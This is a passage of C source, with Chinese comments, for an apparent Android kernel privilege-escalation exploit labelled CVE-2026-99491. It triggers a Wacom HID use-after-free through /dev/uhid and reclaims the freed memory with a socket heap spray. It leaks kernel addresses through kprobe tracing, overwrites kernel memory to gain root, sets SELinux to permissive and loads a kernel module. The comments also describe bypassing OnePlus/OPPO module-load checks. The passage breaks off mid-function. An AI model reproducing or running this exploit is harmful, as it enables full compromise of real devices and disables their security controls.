/*
 * CVE-2026-99491 wacom HID sibling UAF 写 —— root + 脚本入口。
 *
 * 链：uhid 建 touch/pad 两个 input 设备并共享 wacom_shared → 销毁 touch
 * 制造 shared->touch_input 悬垂 → skb spray 回收成假 input_dev → pad 上报
 * SW_MUTE_DEVICE 把固定 8 字节词写到任意内核地址。
 *
 * 用法：
 *   xr99491 <script.sh>
 *
 * 只接受一个参数：脚本路径。该路径同时交给 kernel_offsets_load_from_sh()
 * 解析偏移 JSON，并在拿到 root 后由 /system/bin/sh -p -c 以 "$0" source。
 * 必须带 -p：cred 只改 euid/fsuid，ruid 仍是 2000，mksh 否则会自行降权。
 * 为了拿到 root 会额外补 CAP_SYS_MODULE 并把 SELinux 切到 permissive；
 * 不再加载任何 KSU/ksufd 模块，也不保留 su。
 * 脚本只跑一次，在拿到 root 且 permissive 之后的收尾阶段 fork 一次 sh -p
 * 去 source：它只负责把 ko 释放到 "$SCRIPT_PATH.ko"（不判 root、不 insmod），
 * 模块由本进程用 finit_module 加载——sh 经过 exec，caps 被 SECBIT_NOROOT
 * 清成 0，脚本里的 insmod 只会拿到静默 EPERM。
 * 脚本跑完再调用 check_oplus_device_bypass()（oneplus_bypass_bridge.cpp /
 * kernel_module_kit）：OnePlus / OPPO 机型顺手做掉 OPlus 的模块加载校验绕过，
 * 其余机型直接返回 0，不影响主流程。
 *
 * AVC 兼容 5.10~6.18：有 avc_lookup 符号的内核直接 kretprobe 拿节点；
 * 6.18 的 avc_lookup 被 LTO 内联，才退回 hash+slide（需要 LINK_* 常量）。
 *
 * 编译：见同级 build.ps1（C 用 clang、C++ 桥接用 clang++，最后 clang++
 * 静态链接 kernel_module_kit 的 libkernel_module_kit_static.a）。
 * 运行必须用 shell 身份（uid=2000），不能用 su -c 启动。
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <linux/uhid.h>

#include "kernel_offsets.h"
#include "patch_json.h"
#include "oneplus_bypass_bridge.h"

#define WACOM_VID   0x056a
#define PID_TOUCH   0x1101
#define PID_PAD     0x1102
#define PHYS_PAIR   "uhidpair/99"

#define TRACE_DIR   "/sys/kernel/tracing"
#define SELINUX_ENFORCE "/sys/fs/selinux/enforce"

/* AVC 段的写失手重试轮数 */
#define AVC_ATTEMPTS 3

/* 拿到 root 后写进本进程（以及 fork 出的 sh）的 comm，宿主机凭它识别脚本进程 */
#define SKROOT_COMM "skroot_cve99491"

/*
 * 脚本跑完时打给外层 adb shell 的结束标志，必须和 GuideScripts.DONE_MARKER
 * （PermissionManager）一致。外层是前台等本进程退出来判断结束的，而脚本必须
 * 由 sh -p 以 $0 source 才不丢 caps，所以最后一段改成 fork + waitpid：子进程
 * 跑脚本，父进程等它真正结束（或任一条提前返回的失败路径）再打这个标志。
 */
#define SKROOT_DONE_MARKER "__SKROOT_HOTLOAD_DONE__"

/*
 * .ko 落到哪个路径：argv[2] 可覆盖，缺省 <script>.ko。脚本自己写这个文件，
 * 写完由 insmod_ko() 加载。
 */
static char g_ko_path[1024];

/*
 * mksh 的 here-doc 会先落到 $TMPDIR/shXXXXXX.tmp，再把它喂给 base64。
 * 默认目录 /data/local 是 0711 root:shell，ruid=2000 建不了文件，于是报
 * "can't create temporary file"。这里在提权前（ruid=euid=2000）建好专用目录，
 * 属主天然是 2000；提权后 fsuid=0 再建就是 root 属主，而 mksh 用
 * access(W_OK|X_OK) 按 ruid 判定，会直接把 TMPDIR 丢掉并回落到 /data/local。
 */
#define TMP_DIR "/data/local/tmp/.skroot_cve99491"

#define SPRAY_LEN      1664UL
#define SPRAY_PAIRS    24

static int spray_fd[SPRAY_PAIRS][2];

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d,
    0x09, 0x04,
    0xa1, 0x01,
    0x85, 0x01,
    0x05, 0x0d,
    0x09, 0x22,
    0xa1, 0x00,
    0x09, 0x42,
    0x15, 0x00,
    0x25, 0x01,
    0x75, 0x01,
    0x95, 0x01,
    0x81, 0x02,
    0x09, 0x32,
    0x15, 0x00, 0x25, 0x01,
    0x75, 0x01, 0x95, 0x01,
    0x81, 0x02,
    0x05, 0x01,
    0x09, 0x30,
    0x16, 0x01, 0x00,
    0x26, 0xff, 0x7f,
    0x75, 0x10,
    0x95, 0x01,
    0x81, 0x02,
    0x09, 0x31,
    0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01,
    0x81, 0x02,
    0xc0,
    0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d,
    0x09, 0x01,
    0xa1, 0x01,
    0x85, 0x02,
    0x05, 0x0d,
    0x09, 0x39,
    0xa1, 0x00,
    0x06, 0x0d, 0xff,
    0x0a, 0x54, 0x04,
    0x15, 0x00,
    0x25, 0x01,
    0x75, 0x01,
    0x95, 0x01,
    0x81, 0x02,
    0x0a, 0x95, 0x09,
    0x15, 0x00, 0x25, 0x01,
    0x75, 0x01, 0x95, 0x01,
    0x81, 0x02,
    0xc0,
    0xc0
};

static void phase(const char *tag)
{
    printf("PHASE %s\n", tag);
    fflush(stdout);
}

/*
 * 所有结束路径都从这里打结束标志。外层 adb shell 只认这一行，失败/半成功
 * 也要打，否则那边会一直等本进程退出直到超时。
 */
static void done_marker(void)
{
    printf("%s\n", SKROOT_DONE_MARKER);
    fflush(stdout);
}

/* append=0 用 O_TRUNC（清空 trace 必须这样），append=1 用 O_APPEND */
static int trace_write(const char *path, const char *text, int append)
{
    int flags = O_WRONLY | O_CLOEXEC | (append ? O_APPEND : O_TRUNC);
    size_t len = strlen(text);
    int fd = open(path, flags);

    if (fd < 0)
        return -1;
    if (write(fd, text, len) != (ssize_t)len) {
        close(fd);
        return -1;
    }
    close(fd);
    return 0;
}

/*
 * 收尾：关 tracing、删掉本工具挂过的全部探针，wipe 非 0 时再清空 trace
 * 缓冲区（里面有 cred/avd 等内核地址，只有 root 才写得动）。
 * 幂等，任何函数退出前都可重复调用；失败一律忽略，不影响主流程。
 */
static void trace_cleanup(int wipe)
{
    static const char *const evs[] = {
        "-:irq/vtc\n",
        "-:irq/vlnwr\n",
        "-:irq/vden\n",
        "-:irq/vlook\n",
        "-:irq/vavc\n",
    };
    size_t i;

    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    for (i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        trace_write(TRACE_DIR "/kprobe_events", evs[i], 1);
    if (wipe)
        trace_write(TRACE_DIR "/trace", "", 0);
}

/*
 * 两次改名：第一跳登记标记，第二跳的 $comm 才是该标记，据此在 trace 里
 * 锁定本进程那一条记录。
 */
static unsigned long long read_self_cred(void)
{
    char line[512];
    unsigned long long cred = 0;
    FILE *f;

    prctl(PR_SET_NAME, "p3probe", 0, 0, 0);
    usleep(60 * 1000);
    prctl(PR_SET_NAME, "p3cred", 0, 0, 0);
    usleep(60 * 1000);

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "read trace failed: %s\n", strerror(errno));
        return 0;
    }
    while (fgets(line, sizeof(line), f)) {
        char *tag = strstr(line, "comm=\"p3probe\"");
        char *p;

        if (!tag)
            continue;
        p = strstr(line, "cred=0x");
        if (!p)
            continue;
        cred = strtoull(p + 7, NULL, 16);
        break;
    }
    fclose(f);
    return cred;
}

/* ---- SELinux：脚本要 insmod，permissive 必须一直留到脚本结束 ---- */

static int read_enforce(void)
{
    char val[8];
    int fd = open(SELINUX_ENFORCE, O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, val, sizeof(val) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    val[n] = '\0';
    return val[0] == '0' ? 0 : 1;
}

/* 写 enforce=0；成功返回 0。这里不回写 "1"，脚本里的 insmod 需要这个窗口 */
static int try_enforce(void)
{
    int fd, rc;
    ssize_t n;

    fd = open(SELINUX_ENFORCE, O_WRONLY | O_CLOEXEC);
    if (fd < 0) {
        printf("[-] open %s failed: %s (errno=%d)\n",
               SELINUX_ENFORCE, strerror(errno), errno);
        return -1;
    }
    errno = 0;
    n = write(fd, "0", 1);
    printf("[*] write \"0\": n=%zd errno=%d (%s)\n", n, errno, strerror(errno));
    close(fd);

    rc = read_enforce();
    return rc == 0 ? 0 : -1;
}

/*
 * 用 kprobe 读 ksys_write 的 lr 反推 KASLR slide。
 * fetchargs 打出来的是原始十六进制值，不受 kptr_restrict 影响。
 */
static unsigned long long read_slide(void)
{
    char line[512];
    unsigned long long lr = 0;
    FILE *f;
    int fd;

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlnwr\n", 1);
    if (trace_write(TRACE_DIR "/kprobe_events",
                    "p:irq/vlnwr ksys_write lr=%x30\n", 1) < 0) {
        fprintf(stderr, "[-] attach slide probe failed\n");
        return 0;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    /* 多触发几次，单次可能落在别的 CPU 上没被抓到 */
    fd = open("/dev/null", O_WRONLY | O_CLOEXEC);
    if (fd >= 0) {
        int i;

        for (i = 0; i < 4; i++)
            (void)!write(fd, "x", 1);
        close(fd);
    }
    usleep(150 * 1000);

    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);

    f = fopen(TRACE_DIR "/trace", "re");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            char *p = strstr(line, "vlnwr:");

            if (!p)
                continue;
            p = strstr(p, "lr=0x");
            if (p) {
                lr = strtoull(p + 5, NULL, 16);
                break;
            }
        }
        fclose(f);
    }
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlnwr\n", 1);

    if (!lr)
        return 0;
    /* 无符号减法自动回绕，不需要额外掩码 */
    return lr - LINK_KSYS_WRITE_LR;
}

/*
 * LINK_* 只对 6.18 这个 build 有意义。5.10~6.12 优先 avc_lookup；
 * 如果 lookup 不可用，只有在 6.18 或 JSON 显式开启 ALLOW_SLIDE_AVC
 * 并配置 LINK_* 时才允许退回 hash+slide，避免拿错 slide 去写内核。
 */
static int kernel_is_6_18(void)
{
    struct utsname u;

    if (uname(&u) < 0)
        return 0;
    return strncmp(u.release, "6.18.", 5) == 0;
}

static int slide_avc_allowed(void)
{
    if (!LINK_KSYS_WRITE_LR || !LINK_SELINUX_AVC)
        return 0;
    return g_link_slide_configured || kernel_is_6_18();
}

/*
 * 一次 AVC 观测：返回 ssid、avd 指针，以及 avc_denied 当时看到的 avd->flags。
 * SID 每次开机都可能不同，hash 不能写死；flags 用来判断节点写入是否真的生效。
 */
struct avc_state {
    unsigned int ssid;
    unsigned long long avd;
    unsigned int flags;
};

static struct avc_state probe_avc_state(const char *tag)
{
    struct avc_state st = { 0, 0, 0 };
    char line[512];
    char pat[64];
    char probe[256];
    FILE *f;

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vden\n", 1);
    snprintf(probe, sizeof(probe),
             "p:irq/vden avc_denied ssid=$arg1:u32 req=$arg4:u32 "
             "avd=$stack0:x64 fl=+0x%x($stack0):u32 comm=$comm:string",
             (unsigned int)OFF_AVD_FLAGS);
    if (trace_write(TRACE_DIR "/kprobe_events", probe, 1) < 0) {
        fprintf(stderr, "[-] attach avc probe failed\n");
        return st;
    }
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    prctl(PR_SET_NAME, tag, 0, 0, 0);
    usleep(60 * 1000);
    /* 目的只在于让内核记一条 AVC 决策，失败正是预期 */
    try_enforce();

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "[-] read trace failed: %s\n", strerror(errno));
        trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
        trace_write(TRACE_DIR "/kprobe_events", "-:irq/vden\n", 1);
        return st;
    }
    snprintf(pat, sizeof(pat), "comm=\"%s\"", tag);
    while (fgets(line, sizeof(line), f)) {
        char *p;

        if (!strstr(line, pat))
            continue;
        if (!strstr(line, "req=128"))
            continue;
        p = strstr(line, "ssid=");
        if (!p)
            continue;
        st.ssid = (unsigned int)strtoul(p + 5, NULL, 10);
        p = strstr(line, "avd=0x");
        if (p)
            st.avd = strtoull(p + 6, NULL, 16);
        p = strstr(line, "fl=");
        if (p)
            st.flags = (unsigned int)strtoul(p + 3, NULL, 10);
        break;
    }
    fclose(f);
    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vden\n", 1);
    return st;
}

/*
 * avc_lookup 的 kretprobe：直接拿 struct avc_node *。
 * 5.10/5.15: avc_lookup(avc, ssid, tsid, tclass) -> $arg2/$arg3/$arg4
 * 6.6+:      avc_lookup(ssid, tsid, tclass)     -> $arg1/$arg2/$arg3
 * 6.18 的 avc_lookup 被 LTO 内联，符号通常不在，挂不上就回退 hash+slide。
 */
static unsigned long long hex_field(const char *line, const char *name)
{
    char pat[32];
    const char *p;
    int n = snprintf(pat, sizeof(pat), "%s=0x", name);

    if (n <= 0 || (size_t)n >= sizeof(pat))
        return 0;
    p = strstr(line, pat);
    if (!p)
        return 0;
    return strtoull(p + n, NULL, 16);
}

static unsigned long long probe_avc_lookup(unsigned int ssid)
{
    char line[512];
    unsigned long long node = 0;
    FILE *f;

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlook\n", 1);
    if (trace_write(TRACE_DIR "/kprobe_events",
                    "r:irq/vlook avc_lookup ret=$retval:x64 "
                    "a1=$arg1:x64 a2=$arg2:x64 a3=$arg3:x64 "
                    "a4=$arg4:x64 comm=$comm:string\n", 1) < 0) {
        printf("[*] avc_lookup unavailable (symbol missing or inlined)\n");
        return 0;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    prctl(PR_SET_NAME, "p3look", 0, 0, 0);
    usleep(60 * 1000);
    /* 第一次可能是 cache miss，第二次才会命中刚插入的节点 */
    try_enforce();
    usleep(60 * 1000);
    try_enforce();
    usleep(60 * 1000);

    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);

    f = fopen(TRACE_DIR "/trace", "r");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            unsigned long long ret, a1, a2, a3, a4;

            if (!strstr(line, "comm=\"p3look\""))
                continue;
            ret = hex_field(line, "ret");
            a1 = hex_field(line, "a1");
            a2 = hex_field(line, "a2");
            a3 = hex_field(line, "a3");
            a4 = hex_field(line, "a4");

            if (ret < 0xffffff8000000000ULL)
                continue;
            /* 6.6+：arg1=ssid, arg2=tsid, arg3=tclass */
            if ((a1 & 0xffffffffULL) == ssid &&
                (a2 & 0xffffffffULL) == 2 &&
                (a3 & 0xffffffffULL) == 1) {
                node = ret;
                break;
            }
            /* 5.10/5.15：arg1=avc, arg2=ssid, arg3=tsid, arg4=tclass */
            if ((a2 & 0xffffffffULL) == ssid &&
                (a3 & 0xffffffffULL) == 2 &&
                (a4 & 0xffffffffULL) == 1) {
                node = ret;
                break;
            }
        }
        fclose(f);
    }

    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vlook\n", 1);
    if (node)
        printf("[+] avc_lookup: ssid=%u node=0x%llx (slide not needed)\n",
               ssid, node);
    return node;
}

/*
 * 读 AVC 哈希槽里 (ssid=本进程, tsid=SECINITSID_SECURITY, tclass=SECCLASS_SECURITY)
 * 那条决策的节点地址。hash 由 (ssid ^ (tsid<<2) ^ (tclass<<4)) & 511 算出，
 * 槽首指针落在 selinux_avc + OFF_AVC_SLOTS + hash*8。
 */
static unsigned long long read_avc_node(unsigned int ssid)
{
    char line[512];
    char probe[256];
    unsigned long long node = 0;
    unsigned int hash = (ssid ^ (2u << 2) ^ (1u << 4)) & 511u;
    unsigned long long offs = (unsigned long long)OFF_AVC_SLOTS +
                              (unsigned long long)hash * 8;
    FILE *f;

    printf("[*] ssid=%u  hash=%u  slot=selinux_avc+0x%llx\n", ssid, hash, offs);

    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vavc\n", 1);
    snprintf(probe, sizeof(probe),
             "p:irq/vavc __set_task_comm n=@selinux_avc+0x%llx:x64 comm=$comm:string\n", offs);
    if (trace_write(TRACE_DIR "/kprobe_events", probe, 1) < 0) {
        fprintf(stderr, "[-] attach avc slot probe failed\n");
        return 0;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);

    prctl(PR_SET_NAME, "p3avc1", 0, 0, 0);
    usleep(60 * 1000);
    prctl(PR_SET_NAME, "p3avc2", 0, 0, 0);
    usleep(60 * 1000);

    f = fopen(TRACE_DIR "/trace", "r");
    if (!f) {
        fprintf(stderr, "[-] read trace failed: %s\n", strerror(errno));
        trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
        trace_write(TRACE_DIR "/kprobe_events", "-:irq/vavc\n", 1);
        return 0;
    }
    while (fgets(line, sizeof(line), f)) {
        char *tag = strstr(line, "comm=\"p3avc1\"");
        char *p;

        if (!tag)
            continue;
        p = strstr(line, "n=0x");
        if (!p)
            continue;
        node = strtoull(p + 2, NULL, 16);
        /*
         * hlist_add_head_rcu(&node->list, ...) 挂进槽里的是 &node->list，
         * 而 list 在 avc_node 内偏移 OFF_NODE_LIST，所以槽里存的是
         * 节点 + OFF_NODE_LIST，必须回退才是节点起始地址。
         */
        if (node)
            node -= OFF_NODE_LIST;
        break;
    }
    fclose(f);
    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vavc\n", 1);
    return node;
}

static int uhid_open(void)
{
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC);

    if (fd < 0)
        fprintf(stderr, "cannot open /dev/uhid: %s (errno=%d)\n",
                strerror(errno), errno);
    return fd;
}

static int uhid_create(int fd, const char *name, unsigned short pid,
                       const char *phys, const unsigned char *rd, size_t rdlen)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    snprintf((char *)ev.u.create2.name, sizeof(ev.u.create2.name), "%s", name);
    ev.u.create2.bus     = BUS_USB;
    ev.u.create2.vendor  = WACOM_VID;
    ev.u.create2.product = pid;
    snprintf((char *)ev.u.create2.phys, sizeof(ev.u.create2.phys), "%s", phys);

    if (rdlen > sizeof(ev.u.create2.rd_data)) {
        fprintf(stderr, "rdesc too long: %zu\n", rdlen);
        return -1;
    }
    memcpy(ev.u.create2.rd_data, rd, rdlen);
    ev.u.create2.rd_size = (unsigned short)rdlen;

    if (write(fd, &ev, sizeof(ev)) < 0) {
        fprintf(stderr, "UHID_CREATE2(%s) failed: %s (errno=%d)\n",
                name, strerror(errno), errno);
        return -1;
    }
    return 0;
}

static int uhid_report(int fd, const unsigned char *data, size_t n)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = (unsigned short)n;
    memcpy(ev.u.input2.data, data, n);
    if (write(fd, &ev, sizeof(ev)) < 0) {
        fprintf(stderr, "UHID_INPUT2 failed: %s (errno=%d)\n",
                strerror(errno), errno);
        return -1;
    }
    return 0;
}

static void uhid_destroy(int fd)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    (void)write(fd, &ev, sizeof(ev));
    close(fd);
}

static int spray_setup(void)
{
    int rcv = 1048576;

    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static long spray_fire(long n, const unsigned char *buf)
{
    cpu_set_t saved, one;
    long sent = 0;

    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;

    long per_cpu = n / 8;

    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);

            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
            sent++;
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return sent;
}

static int spray_spread(long n, long ms, const unsigned char *buf)
{
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;

    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep((useconds_t)gap_us);
    }
    return 0;
}

/* 收掉上一轮 spray 的 skb，否则下一次分不到新的 kmalloc-2k */
static void spray_drain(void)
{
    unsigned char tmp[4096];
    long freed = 0;

    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);

            if (n <= 0)
                break;
            freed++;
        }
    }
    if (freed)
        printf("[*] drain freed %ld skbs\n", freed);
}

/*
 * mode 0：开关词 {EV_SW, SW_MUTE_DEVICE, 0} = 05 00 0e 00 00 00 00 00
 * mode 1：8 个零字节。EV_SW 被 swbit=0 丢掉，只剩 input_sync 的
 *         SYN_REPORT 词；num_vals 停在 0，不会触发 input_pass_values。
 * mode 2：开关词 {EV_SW, SW_MUTE_DEVICE, 1} = 05 00 0e 00 01 00 00 00
 *         sw 位必须预置 0，否则 !!test_bit != value 不成立会被丢掉。
 */
static void build_fake_dev(unsigned char *buf, size_t len,
                           unsigned long long vals_target, int mode)
{
    unsigned long long evbit = (mode == 1) ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = (mode == 1) ? 0ULL : (1ULL << 14);
    unsigned long long sw_state = (mode == 2) ? 0ULL : (1ULL << 14);
    unsigned int num_vals = 0;
    unsigned int max_vals = 0x1000;
    unsigned int inhibited = 0;

    memset(buf, 0, len);
    memcpy(buf + OFF_EVBIT, &evbit, 8);
    memcpy(buf + OFF_SWBIT, &swbit, 8);
    if (mode != 1)
        memcpy(buf + OFF_SW, &sw_state, 8);
    memcpy(buf + OFF_NUM_VALS, &num_vals, 4);
    memcpy(buf + OFF_MAX_VALS, &max_vals, 4);
    memcpy(buf + OFF_VALS, &vals_target, 8);
    memcpy(buf + OFF_INHIBITED, &inhibited, 4);
}

static void dump_caps(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];

    if (!f) {
        perror("/proc/self/status");
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
            !strncmp(line, "CapInh:", 7) || !strncmp(line, "CapPrm:", 7) ||
            !strncmp(line, "CapEff:", 7) || !strncmp(line, "CapBnd:", 7) ||
            !strncmp(line, "CapAmb:", 7))
            printf("%s", line);
    }
    fclose(f);
}

/*
 * 取 /proc/self/status 里某个 cap 字段的某一位。dump_caps 只打印不判断，
 * 改偏了要到 execve 之后才暴露，这里给个能断言的口子。
 */
static int status_cap_bit(const char *field, int bit)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    size_t n = strlen(field);
    int ret = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        unsigned long long v;

        if (strncmp(line, field, n))
            continue;
        if (sscanf(line + n, " %llx", &v) == 1)
            ret = (int)((v >> bit) & 1ULL);
        break;
    }
    fclose(f);
    return ret;
}

/*
 * 只改自己：prctl 直接改本任务的 comm，不碰 /proc，也不动别人的进程。
 * 之后 execl 出去的 sh 还是同一个 task，命令行里再写一次 /proc/$$/comm。
 */
static void set_self_comm(void)
{
    if (prctl(PR_SET_NAME, SKROOT_COMM, 0, 0, 0) < 0) {
        fprintf(stderr, "[-] set self comm failed: %s\n", strerror(errno));
        return;
    }
    printf("[*] comm -> %s\n", SKROOT_COMM);
}

static int run_root_script(void) {
    int status = 0;
    pid_t sh;

    fflush(stdout);
    sh = fork();
    if (sh == 0) {
        /* here-doc 落盘用的目录，只影响这个 sh 及其子进程 */
        setenv("TMPDIR", TMP_DIR, 1);
        execl("/system/bin/sh", "sh", "-p", "-c",
              "printf '" SKROOT_COMM "' > /proc/$$/comm 2>/dev/null; "
              ". \"$0\"",
              g_root_script_path, NULL);
        fprintf(stderr, "[-] execl failed: %s\n", strerror(errno));
        _exit(127);
    }
    if (sh < 0) {
        fprintf(stderr, "[-] fork failed: %s\n", strerror(errno));
        return -1;
    }

    while (waitpid(sh, &status, 0) < 0 && errno == EINTR);
    printf("[root] %s exit=%d\n", g_root_script_path, WIFEXITED(status) ? WEXITSTATUS(status) : -1);
    fflush(stdout);
    return WIFEXITED(status) ? WEXITSTATUS(status) : 1;
}

/*
 * 与脚本里的 dmesg -c 等价，走 syslog(2)（进程已 euid=0 且 SELinux permissive；
 * 唯一可能挡住的是 kernel.dmesg_restrict=1 而本进程没有 CAP_SYSLOG —— 那个
 * bit34 塞不进 UAF 的 8 字节词，所以失败只提示，不影响主流程）。
 */
#define SYSLOG_ACTION_READ_CLEAR 4
#define SYSLOG_ACTION_CLEAR      5

static int kmsg_clear(void)
{
    return (int)syscall(__NR_syslog, SYSLOG_ACTION_CLEAR, NULL, 0);
}

/* dmesg -c | head -n N */
static void kmsg_dump_clear(int max_lines)
{
    static char kb[32 * 1024];
    int n, i;
    char *p, *nl;

    n = (int)syscall(__NR_syslog, SYSLOG_ACTION_READ_CLEAR, kb, (int)sizeof(kb) - 1);
    if (n <= 0) {
        printf("[i] dmesg: 不可用 rc=%d errno=%d (%s)\n", n, errno, strerror(errno));
        return;
    }
    kb[n] = '\0';
    for (p = kb, i = 0; i < max_lines && *p; i++) {
        nl = strchr(p, '\n');
        if (nl)
            *nl = '\0';
        printf("[dmesg] %s\n", p);
        if (!nl)
            break;
        p = nl + 1;
    }
    fflush(stdout);
}

static int finit_module_once(const char *ko_path, int *err_out)
{
    int fd, rc;

    fd = open(ko_path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        *err_out = errno;
        return -1;
    }
    errno = 0;
    rc = (int)syscall(__NR_finit_module, fd, "", 0);
    *err_out = errno;
    close(fd);
    return rc;
}

static int insmod_ko(const char *ko_path)
{
    struct stat st;
    int rc, err;

    if (stat(ko_path, &st) < 0) {
        printf("[-] ko 不存在: %s (%s)，脚本释放失败\n", ko_path, strerror(errno));
        return -1;
    }
    if (st.st_size == 0) {
        printf("[-] ko 是空文件: %s，脚本释放失败\n", ko_path);
        return -1;
    }

    rc = finit_module_once(ko_path, &err);
    if (rc == 0 || err == EBADF) {
        printf("[+] finit_module ok: %s (rc=%d errno=%d %s)\n",
               ko_path, rc, err, strerror(err));
        unlink(ko_path);
        return 0;
    }

    printf("[i] finit_module#1 rc=%d errno=%d (%s)，清 dmesg 后重试\n",
           rc, err, strerror(err));
    if (kmsg_clear() < 0)
        printf("[i] dmesg 清空失败: %s\n", strerror(errno));

    rc = finit_module_once(ko_path, &err);
    kmsg_dump_clear(20);
    if (rc == 0 || err == EBADF) {
        printf("[+] finit_module ok: %s (rc=%d errno=%d %s)\n",
               ko_path, rc, err, strerror(err));
        unlink(ko_path);
        return 0;
    }

    printf("[-] finit_module#2 rc=%d errno=%d (%s)，模块未加载\n",
           rc, err, strerror(err));
    return -1;
}

/*
 * 提权后 sh 的 fsuid=0、egid 也被一起改坏，对 /data/local/tmp 只剩 other 位，
 * 自己建不了文件（"can't create ...: Permission denied"）。这里先用本进程
 * （euid=0，有 CAP_DAC_OVERRIDE）把 0666 空文件建好，脚本只做覆盖写，
 * 就不再依赖目录的属主和权限位。
 */
static void prepare_ko_target(const char *ko_path)
{
    struct stat st;
    int fd;

    fd = open(ko_path, O_WRONLY | O_CREAT | O_CLOEXEC, 0666);
    if (fd < 0 && errno == EACCES) {
        /* 上一轮留下的 0600 残留，删掉重建 */
        unlink(ko_path);
        fd = open(ko_path, O_WRONLY | O_CREAT | O_CLOEXEC, 0666);
    }
    if (fd < 0) {
        printf("[!] create %s: %s，脚本会写不了 ko\n", ko_path, strerror(errno));
        if (stat("/data/local/tmp", &st) == 0)
            printf("[i] /data/local/tmp mode=0%o uid=%u gid=%u\n",
                   st.st_mode & 07777, (unsigned)st.st_uid, (unsigned)st.st_gid);
        fflush(stdout);
        return;
    }
    fchmod(fd, 0666);
    close(fd);
